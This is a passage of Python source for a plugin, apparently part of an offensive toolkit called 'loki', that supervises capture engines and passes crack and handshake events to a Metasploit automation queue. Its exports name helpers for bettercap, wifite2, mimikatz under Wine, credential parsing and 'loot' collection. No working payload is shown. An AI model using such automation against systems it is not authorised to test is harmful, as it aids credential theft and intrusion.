        self._ui = None
        self._cached_state: dict | None = None
        self._shared_state = None
        self._last_tick = 0.0
        self._tick_interval = 0.5

    def on_start(self, loki) -> None:
        cfg = dict(self.config) if isinstance(self.config, dict) else {}
        try:
            self._tick_interval = float(cfg.get("tick_interval", 0.5))
        except (TypeError, ValueError):
            self._tick_interval = 0.5
        # Runtime self-heal is on by default for the real plugin (Linux only).
        cfg.setdefault("auto_install", True)
        iface_dir = None
        if os.name == "posix" and Path("/sys/class/net").is_dir():
            iface_dir = Path("/sys/class/net")
        self.supervisor = CaptureEngineSupervisor(cfg, iface_dir=iface_dir)
        self._shared_state = getattr(loki, "shared_state", None) if loki is not None else None
        try:
            self.supervisor.start()
        except Exception:
            logger.exception("Capture engine supervisor failed to start")
        ui = getattr(loki, "ui", None) if loki is not None else None
        if ui is not None:
            self._ui = ui
            register = getattr(ui, "register_renderer", None)
            if callable(register):
                register("capture_engines", self._render, priority=5)
        self._refresh()

    def on_tick(self, shared_state) -> None:
        if self.supervisor is None:
            return
        now = time.monotonic()
        if now - self._last_tick >= self._tick_interval:
            self._last_tick = now
            try:
                self.supervisor.tick()
            except Exception:
                logger.exception("Capture engine tick failed")
            self._refresh()
        if isinstance(shared_state, dict) and self._cached_state is not None:
            try:
                shared_state["capture_engines"] = self._cached_state
                shared_state["metasploit_queue"] = list(
                    self._cached_state.get("metasploit_queue") or []
                )
                shared_state["tools"] = build_tools_snapshot(shared_state, self._cached_state)
            except Exception:
                logger.debug("Publishing capture tools state failed", exc_info=True)
        elif isinstance(shared_state, dict):
            try:
                shared_state["tools"] = build_tools_snapshot(shared_state, None)
            except Exception:
                logger.debug("Publishing capture tools state failed", exc_info=True)

    def on_stop(self) -> None:
        if self.supervisor is not None:
            try:
                self.supervisor.stop()
            except Exception:
                logger.exception("Capture engine supervisor stop failed")
        self._refresh()
        if self._ui is not None:
            unregister = getattr(self._ui, "unregister_renderer", None)
            if callable(unregister):
                unregister("capture_engines")
            set_status = getattr(self._ui, "set_status", None)
            if callable(set_status):
                set_status("")
            remove_chip = getattr(self._ui, "remove_chip", None)
            if callable(remove_chip):
                remove_chip("capture_engines")

    def _refresh(self) -> None:
        if self.supervisor is None:
            return
        try:
            snapshot = self.supervisor.state
        except Exception:
            logger.exception("Capture engine state snapshot failed")
            return
        self._cached_state = snapshot
        if isinstance(self._shared_state, dict):
            try:
                self._shared_state["capture_engines"] = snapshot
                # Stable hand-off for the msf automation consumer: structured
                # crack/handshake events, no import from that module needed.
                self._shared_state["metasploit_queue"] = list(
                    snapshot.get("metasploit_queue") or []
                )
                self._shared_state["tools"] = build_tools_snapshot(self._shared_state, snapshot)
            except Exception:
                logger.debug("Publishing capture state failed", exc_info=True)
        if self._ui is not None:
            try:
                line = self.supervisor.status_line()
            except Exception:
                line = ""
            set_status = getattr(self._ui, "set_status", None)
            if callable(set_status):
                try:
                    set_status(line)
                except Exception:
                    logger.debug("Could not update UI status line", exc_info=True)
            set_chip = getattr(self._ui, "set_chip", None)
            if callable(set_chip):
                try:
                    set_chip("capture_engines", line, color=(255, 200, 90))
                except Exception:
                    logger.debug("Could not update capture chip", exc_info=True)

    def _render(self, width: int, height: int):
        if self.supervisor is None:
            return None
        return self.supervisor.render(width, height)

    @property
    def state(self) -> dict | None:
        return self._cached_state


Plugin = CaptureEnginesPlugin  # type: ignore[misc]

__all__ = [
    "ENGINES",
    "METASPLOIT_QUEUE_FILE",
    "METASPLOIT_QUEUE_LIMIT",
    "METASPLOIT_SLEEP_DEFAULT",
    "METASPLOIT_SLEEP_MAX",
    "OMNIBUS_WRAPPER_ENV_CLEAR",
    "CaptureEngineSupervisor",
    "CaptureEnginesPlugin",
    "EngineSpec",
    "bettercap_caplets_dir",
    "bettercap_env",
    "bettercap_pcap_path",
    "build_mimikatz",
    "build_tools_snapshot",
    "build_wifite2",
    "collect_metasploit_events",
    "metasploit_script",
    "build_h4x_tools",
    "find_h4x_tools_clone",
    "find_mimikatz_clone",
    "h4x_tools_catalog",
    "h4x_tools_clone_binary",
    "h4x_tools_clone_entry",
    "h4x_tools_clone_fix",
    "h4x_tools_clone_info",
    "h4x_tools_clone_line",
    "h4x_tools_clone_roots",
    "h4x_tools_deps_ok",
    "h4x_tools_out_dir",
    "h4x_tools_python",
    "parse_h4x_tools_listing",
    "mimikatz_clone_binary",
    "mimikatz_clone_exe",
    "mimikatz_clone_fix",
    "mimikatz_clone_info",
    "mimikatz_clone_line",
    "mimikatz_clone_roots",
    "mimikatz_loot_dir",
    "mimikatz_loot_items",
    "mimikatz_wine",
    "omnibus_wrapper_command",
    "parse_mimikatz_credentials",
    "parse_potfile_line",
    "parse_potfiles",
    "plugin_tool_rows",
    "resolve_paths",
    "spawn_command",
    "spawn_env",
]
